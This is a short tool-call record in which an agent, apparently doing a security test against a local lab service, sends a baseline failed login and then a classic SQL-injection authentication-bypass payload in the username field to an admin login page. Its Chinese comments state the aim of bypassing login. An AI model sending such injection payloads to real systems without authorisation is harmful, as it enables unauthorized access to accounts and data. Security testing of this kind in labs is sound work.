# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"login_baseline","params":{"form":{"password":"wrongpass123","username":"admin"},"max-body-size":4096,"method":"POST","timeout":10,"url":"http://127.0.0.1:32986/admin.php"},"reason":"基线：错误口令登录，确认失败响应形态","tool_name":"do_http_request"},{"identifier":"login_sqli_bypass","params":{"form":{"password":"x","username":"admin' OR '1'='1'-- -"},"max-body-size":4096,"method":"POST","timeout":10,"url":"http://127.0.0.1:32986/admin.php"},"reason":"测试登录处 SQL 注入身份绕过","tool_name":"do_http_request"}],"identifier":"login_baseline_and_sqli"}
```

